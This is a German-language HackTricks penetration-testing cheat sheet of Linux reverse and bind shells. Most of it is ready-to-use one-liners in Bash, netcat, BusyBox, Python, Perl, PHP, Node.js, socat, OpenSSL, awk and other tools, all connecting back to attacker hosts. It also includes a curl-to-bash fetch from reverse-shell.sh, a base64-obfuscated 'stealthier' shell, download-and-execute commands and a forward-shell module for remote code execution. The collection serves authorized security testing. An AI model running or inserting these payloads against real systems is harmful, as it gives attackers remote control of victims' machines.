# <span class="translation-source-anchor" id="shells---linux"></span>Shells – Linux

{{#include ../../banners/hacktricks-training.md}}

**Wenn Sie Fragen zu einer dieser Shells haben, können Sie sie mit** [**https://explainshell.com/**](https://explainshell.com/) überprüfen.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="full-tty"></span>Vollständiges TTY

**Sobald Sie eine Reverse-Shell erhalten haben**[ **lesen Sie diese Seite, um ein vollständiges TTY zu erhalten**](full-ttys.md).

Die unten zusammengestellten grundlegenden Reverse-Shell-Payloads sind auch in den Cheat Sheets von HighOn.Coffee und PayloadsAllTheThings dokumentiert. Prüfen Sie vor der Auswahl, ob der Interpreter und die benötigten Hilfsprogramme auf dem Zielsystem verfügbar sind.<sup>[[1]](#references)[[4]](#references)</sup>

## Bash | sh

```bash
curl https://reverse-shell.sh/1.1.1.1:3000 | bash
bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0<&196;exec 196<>/dev/tcp/<ATTACKER-IP>/<PORT>; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/<ATTACKER-IP>/<PORT>; while read line 0<&5; do $line 2>&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/10.10.10.10/9091
#after getting the previous shell to get the output to execute
exec >&0
```

Vergessen Sie nicht, auch andere Shells zu prüfen: sh, ash, bsh, csh, ksh, zsh, pdksh, tcsh und bash.

### <span class="translation-source-anchor" id="symbol-safe-shell"></span>Symbol-sichere Shell

```bash
#If you need a more stable connection do:
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'

#Stealthier method
#B64 encode the shell like: echo "bash -c 'bash -i >& /dev/tcp/10.8.4.185/4444 0>&1'" | base64 -w0
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

#### <span class="translation-source-anchor" id="shell-explanation"></span>Erklärung zur Shell

Die folgenden Punkte fassen das dokumentierte Verhalten von Bash bei interaktiven Shells und Umleitungen zusammen:<sup>[[10]](#references)[[11]](#references)</sup>

1. **`bash -i`**: Dieser Teil des Befehls startet eine interaktive Bash-Shell (`-i`).
2. **`>&`**: Dieser Teil des Befehls ist eine Kurzschreibweise, um **sowohl die Standardausgabe** (`stdout`), als auch **die Standardfehlerausgabe** (`stderr`) an dasselbe **Ziel** umzuleiten.
3. **`/dev/tcp/<ATTACKER-IP>/<PORT>`**: Dies ist eine spezielle Datei, die **eine TCP-Verbindung zur angegebenen IP-Adresse und zum angegebenen Port darstellt**.
   - Indem **die Ausgabe- und Fehlerdatenströme in diese Datei umgeleitet werden**, sendet der Befehl die Ausgabe der interaktiven Shell-Sitzung effektiv an den Rechner des Angreifers.
4. **`0>&1`**: Dieser Teil des Befehls **leitet die Standardeingabe (`stdin`) an dasselbe Ziel wie die Standardausgabe (`stdout`) um**.

### <span class="translation-source-anchor" id="create-in-file-and-execute"></span>In Datei erstellen und ausführen

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/1<ATTACKER-IP>/<PORT> 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
wget http://<IP attacker>/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

## Forward-Shell

Wenn RCE verfügbar ist, eine Reverse-Shell aber durch eine Firewall, NAT oder ausgehende Filterung blockiert wird, kann eine Forward-Shell über den RCE-Kanal eine teilweise interaktive Sitzung ermöglichen.<sup>[[12]](#references)</sup>

Ein empfohlenes Tool dafür ist [toboggan](https://github.com/n3rada/toboggan.git), das einen Befehlsausführungsmechanismus in eine interaktive Sitzung einbindet.<sup>[[12]](#references)</sup>

Um toboggan zu verwenden, erstellen Sie ein Python-Modul, das auf den RCE-Kontext Ihres Zielsystems zugeschnitten ist. Die Modulschnittstelle erwartet eine Funktion `execute(command, timeout)`, die die Befehlsausgabe zurückgibt.<sup>[[12]](#references)</sup> Ein Modul namens `nix.py` könnte beispielsweise wie folgt aufgebaut sein:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Führen Sie das Modul mit der aktuellen Befehlszeilensyntax von toboggan aus:<sup>[[12]](#references)</sup>

```shell
toboggan nix.py
```

Dadurch wird die interaktive Sitzung gestartet. Für das integrierte Burp-Suite-Backend verwenden Sie `toboggan --request burp_request.xml`; für ein Backend mit Befehls-Wrapper verwenden Sie `toboggan --exec-wrapper '<command_template>'`.<sup>[[12]](#references)</sup>

Eine weitere Möglichkeit ist die Forward-Shell-Implementierung von `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[13]](#references)</sup>

Sie müssen die folgenden Teile ändern:<sup>[[13]](#references)</sup>

- Die URL des anfälligen Hosts
- Das Präfix und Suffix Ihrer Payload (falls vorhanden)
- Die Art, wie die Payload gesendet wird (Header? Daten? zusätzliche Informationen?)

Anschließend können Sie **Befehle senden** oder den **`upgrade`-Befehl** verwenden, um ein vollständiges PTY zu erhalten; die Implementierung fragt die Ausgabe in einem ungefähren Intervall von 1,3 Sekunden ab.<sup>[[13]](#references)</sup>

## Netcat

```bash
nc -e /bin/sh <ATTACKER-IP> <PORT>
nc <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER-IP> <PORT> >/tmp/f
nc <ATTACKER-IP> <PORT1>| /bin/bash | nc <ATTACKER-IP> <PORT2>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## BusyBox

BusyBox vereint viele Dienstprogramme in einer einzigen kleinen ausführbaren Datei und ist auf kleinen oder eingebetteten Linux-Systemen weit verbreitet. Falls kein eigenständiges `nc` vorhanden ist, prüfen Sie, ob BusyBox es bereitstellt:<sup>[[8]](#references)[[19]](#references)</sup>

```bash
busybox --list-full | grep -E '(^|/)nc$'
busybox nc <ATTACKER-IP> <PORT> -e /bin/sh
busybox nc <ATTACKER-IP> <PORT> -e sh
```

Wenn `busybox nc` vorhanden ist, die interaktive Ausführung jedoch unzuverlässig funktioniert, passen Sie das FIFO-Muster aus dem Abschnitt zu `nc` an dieses Applet an:<sup>[[2]](#references)[[8]](#references)</sup>

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc <ATTACKER-IP> <PORT> >/tmp/f
```

## gsocket

Prüfen Sie die offiziellen Bereitstellungsanweisungen unter [https://www.gsocket.io/deploy/](https://www.gsocket.io/deploy/).<sup>[[14]](#references)</sup>

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

## Telnet

```bash
telnet <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet <ATTACKER-IP> <PORT> >/tmp/f
telnet <ATTACKER-IP> <PORT> | /bin/bash | telnet <ATTACKER-IP> <PORT>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | telnet <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## Whois

**Angreifer**

```bash
while true; do nc -l <port>; done
```

Verwenden Sie dieselbe Eingabesequenz mit Enter/STRG+D, die im Whois-Abschnitt beschrieben wird.<sup>[[3]](#references)</sup>

**Opfer**

```bash
export X=Connected; while true; do X=`eval $(whois -h <IP> -p <Port> "Output: $X")`; sleep 1; done
```

## Python

```bash
#Linux
export RHOST="127.0.0.1";export RPORT=12345;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
#IPv6
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

## Perl

```bash
perl -e 'use Socket;$i="<ATTACKER-IP>";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PHP

```php
// Using 'exec' is the most common method, but assumes that the file descriptor will be 3.
// Using this method may lead to instances where the connection reaches out to the listener and then closes.
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

// Using 'proc_open' makes no assumptions about what the file descriptor will be.
// See https://security.stackexchange.com/a/198944 for more information
<?php $sock=fsockopen("10.0.0.1",1234);$proc=proc_open("/bin/sh -i",array(0=>$sock, 1=>$sock, 2=>$sock), $pipes); ?>

<?php exec("/bin/bash -c 'bash -i >/dev/tcp/10.10.14.8/4444 0>&1'"); ?>
```

## Java

```bash
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Ncat

```bash
victim> ncat <ip> <port,eg.443> --ssl  -c  "bash -i 2>&1"
attacker> ncat -l <port,eg.443> --ssl
```

### <span class="translation-source-anchor" id="through-an-explicit-outbound-proxy"></span>Über einen explizit konfigurierten ausgehenden Proxy

Wenn das Ziel einen HTTP-`CONNECT`- oder SOCKS-Proxy erreichen kann, aber keine direkte TCP-Verbindung zum Listener herstellen kann, verwenden Sie **Ncat** im Verbindungsmodus. Der Proxy muss einen Tunnel zum Host und Port des Listeners zulassen; `CONNECT` leitet erst nach dem Verbindungsaufbau Daten weiter. Eine einfache Shell ist daher **kein** HTTP-Datenverkehr und wird nicht allein dadurch verschlüsselt, dass ein HTTP-Proxy verwendet wird.<sup>[[20]](#references)[[21]](#references)[[22]](#references)</sup>

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443

# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type http --exec "/bin/sh -i" <ATTACKER_HOST> 443

# Target: use this instead for a SOCKS5 proxy
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type socks5 --exec "/bin/sh -i" <ATTACKER_HOST> 443
```

Für einen authentifizierten Proxy unterstützt Ncat `--proxy-auth` oder `NCAT_PROXY_AUTH` (Letzteres verhindert, dass Zugangsdaten in Befehlsargumenten stehen).<sup>[[23]](#references)</sup> Zielhostnamen werden standardmäßig vom Proxy aufgelöst; verwende `--proxy-dns local` nur, wenn eine lokale Namensauflösung erforderlich ist.<sup>[[23]](#references)</sup> Erzwingt der Proxy TLS oder Anwendungsprotokolle über `CONNECT` hinaus, verwende einen geeigneten verschlüsselten Transport, anstatt anzunehmen, dass Port 443 eine unverschlüsselte Shell verschleiert; Weitere Informationen zu WebSocket-basiertem Transport findest du unter [Tunneling und Portweiterleitung](../tunneling-and-port-forwarding.md).<sup>[[22]](#references)[[24]](#references)</sup>

## <span class="translation-source-anchor" id="golang"></span>Go

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","192.168.0.134:8080");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

## Lua

```bash
#Linux
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.0.0.1','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
#Windows & Linux
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## Node.js

```javascript
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "10.17.26.64", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();


or

require('child_process').exec('nc -e /bin/sh [IPADDR] [PORT]')
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/10.10.14.2/6767 0>&1'")

or

-var x = global.process.mainModule.require
-x('child_process').exec('nc [IPADDR] [PORT] -e /bin/bash')

or

// If you get to the constructor of a function you can define and execute another function inside a string
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()


or

// Abuse this syntax to get a reverse shell
var fs = this.process.binding('fs');
var fs = process.binding('fs');

or

https://gitlab.com/0x4ndr3/blog/blob/master/JSgen/JSgen.py
```

## <span class="translation-source-anchor" id="zsh-built-in-tcp"></span>Zsh (integriertes TCP)

```bash
# Requires no external binaries; leverages zsh/net/tcp module
zsh -c 'zmodload zsh/net/tcp; ztcp <ATTACKER-IP> <PORT>; zsh -i <&$REPLY >&$REPLY 2>&$REPLY'
```

## Rustcat (rcat)

[https://github.com/robiot/rustcat](https://github.com/robiot/rustcat) – moderner Netcat-ähnlicher Listener, geschrieben in Rust.<sup>[[5]](#references)</sup>

```bash
# Attacker – interactive listener with history & tab-completion
rcat listen -ib 55600

# Victim – download a Linux release binary and connect back with /bin/bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
  && chmod +x /tmp/rcat \
  && /tmp/rcat connect -s /bin/bash <ATTACKER-IP> 55600
```

Zu den vom Projekt dokumentierten Funktionen gehören:<sup>[[5]](#references)</sup>
- Befehlsverlauf und Tab-Vervollständigung im interaktiven Modus
- `-s`, um die von `connect` verwendete Shell ausführbare Datei auszuwählen

## pwncat-cs

Wenn du bereits **eine beliebige unverschlüsselte Reverse-Shell** hast, aber einen Listener möchtest, der eine besser nutzbare Sitzung einrichten kann, kann `pwncat-cs` die Verbindung verwalten und versuchen, ein entferntes PTY bereitzustellen.<sup>[[7]](#references)</sup>

```bash
# Attacker - catch a plain reverse shell and auto-upgrade it when possible
python3 -m pip install --user pwncat-cs
pwncat-cs -lp 4444

# Victim - reuse any payload from this page
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'
```

Es unterstützt außerdem **verschlüsselte** Kanäle über `ssl-bind` und `ssl-connect`. Du kannst es daher mit `ncat --ssl`- oder `socat OPENSSL:`-Payloads kombinieren, wenn du Transportverschlüsselung benötigst.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="revsh-encrypted--pivot-ready"></span>revsh (verschlüsselt und für Pivoting geeignet)

`revsh` ist ein kleiner C-Client/-Server, der ein vollständiges TTY über einen **verschlüsselten Diffie-Hellman-Tunnel** bereitstellt und optional eine **TUN/TAP** -Schnittstelle für VPN-ähnliches Reverse-Pivoting einbinden kann.<sup>[[6]](#references)</sup>

```bash
# Build after preparing the OpenSSL dependency as described in the repository README
git clone https://github.com/emptymonkey/revsh && cd revsh && make

# Attacker – controller/listener on 443
revsh -c 0.0.0.0:443

# Victim – reverse shell over the encrypted tunnel
./revsh <ATTACKER-IP>:443
```

Zu den von `revsh` dokumentierten nützlichen Optionen gehören:<sup>[[6]](#references)</sup>
- `-b`: Bind-Shell-Modus (an beiden Enden aktivieren)
- `-D [LHOST:]LPORT` oder `-B [RHOST:]RPORT`: dynamische SOCKS-4/4a/5-Weiterleitung
- `-x`: automatische Einrichtung von Proxys deaktivieren, einschließlich der standardmäßigen TUN/TAP-Einrichtung

Der verschlüsselte Tunnel verhindert, dass Shell-Datenverkehr unverschlüsselt übertragen wird, umgeht aber nicht von sich aus die Netzwerkrichtlinien.<sup>[[6]](#references)</sup>

## OpenSSL

In diesem Abschnitt werden die OpenSSL-Befehle `req`, `s_server` und `s_client` verwendet, um ein Zertifikat zu erstellen und eine Shell über TLS zu übertragen.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

Der Angreifer (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port>
```

Das Opfer

```bash
#Linux - one-port TLS shell using a named pipe
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s

#If the target needs SNI / hostname validation to blend with a fronted TLS service
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -servername <DOMAIN> -verify_return_error -verify_hostname <DOMAIN> -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s
```

Das klassische Muster mit **zwei Listenern** kannst du weiterhin verwenden, wenn du getrennte Eingabe- und Ausgabekanäle möchtest.<sup>[[16]](#references)[[17]](#references)</sup>

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

### Bind-Shell

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP:<victim_ip>:1337
```

### Reverse-Shell

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## Awk

```bash
awk 'BEGIN {s = "/inet/tcp/0/<IP>/<PORT>"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## Finger

**Angreifer**

```bash
while true; do nc -l 79; done
```

Um den Befehl zu senden, gib ihn ein, drücke die Eingabetaste und dann STRG+D (um STDIN zu beenden).<sup>[[3]](#references)</sup>

**Opfer**

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

## Gawk

```bash
#!/usr/bin/gawk -f

BEGIN {
        Port    =       8080
        Prompt  =       "bkd> "

        Service = "/inet/tcp/" Port "/0/0"
        while (1) {
                do {
                        printf Prompt |& Service
                        Service |& getline cmd
                        if (cmd) {
                                while ((cmd |& getline) > 0)
                                        print $0 |& Service
                                close(cmd)
                        }
                } while (cmd != "exit")
                close(Service)
        }
}
```

## Xterm

Es wird versucht, eine Verbindung zu deinem System über Port 6001 herzustellen.<sup>[[2]](#references)</sup>

```bash
xterm -display 10.0.0.1:1
```

Um die Reverse-Shell abzufangen, verwende einen X-Server, der wie unten gezeigt auf Port 6001 lauscht.<sup>[[2]](#references)</sup>

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

## Groovy

von [frohoff](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76). HINWEIS: Die Java-Reverse-Shell funktioniert auch mit Groovy.<sup>[[18]](#references)</sup>

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Reverse-Shell-Spickzettel: PHP, ASP, Netcat, Bash und Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Reverse-Shell-Spickzettel](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [3] [Whois und Finger für Reverse-Shells verwenden](https://tcm1911.github.io/posts/whois-and-finger-reverse-shell/)
- [4] [PayloadsAllTheThings – Spickzettel für Reverse-Shells](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [rustcat – Der moderne Port-Listener und die Reverse-Shell](https://github.com/robiot/rustcat)
- [6] [revsh – Eine Reverse-Shell mit Terminalunterstützung, Datentunneling und erweiterten Pivoting-Funktionen](https://github.com/emptymonkey/revsh)
- [7] [pwncat (pwncat-cs) – Plattform für die Post-Exploitation](https://github.com/calebstewart/pwncat)
- [8] [busybox | GTFOBins](https://gtfobins.org/gtfobins/busybox/)
- [9] [explainshell.com](https://explainshell.com/)
- [10] [Bash-Referenzhandbuch: Umleitungen](https://www.gnu.org/s/bash/manual/html_node/Redirections.html)
- [11] [Bash-Referenzhandbuch: Bash aufrufen](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [12] [toboggan](https://github.com/n3rada/toboggan)
- [13] [forward-shell](https://github.com/IppSec/forward-shell)
- [14] [Bereitstellungsanleitung für Global Socket](https://www.gsocket.io/deploy/)
- [15] [openssl-req](https://docs.openssl.org/4.0/man1/openssl-req/)
- [16] [openssl-s_server](https://docs.openssl.org/master/man1/openssl-s_server/)
- [17] [openssl-s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [18] [Reverse-Shell ausschließlich mit Groovy/Java](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)
- [19] [BusyBox](https://busybox.net/about.html)
- [20] [Ncat-Proxying](https://nmap.org/ncat/guide/ncat-proxy.html)
- [21] [Ncat-Befehlsausführung](https://nmap.org/ncat/guide/ncat-exec.html)
- [22] [RFC 9110: CONNECT](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)
- [23] [Ncat-Referenzhandbuch](https://nmap.org/book/ncat-man.html)
- [24] [wstunnel-README](https://github.com/erebe/wstunnel/blob/main/README.md)

{{#include ../../banners/hacktricks-training.md}}
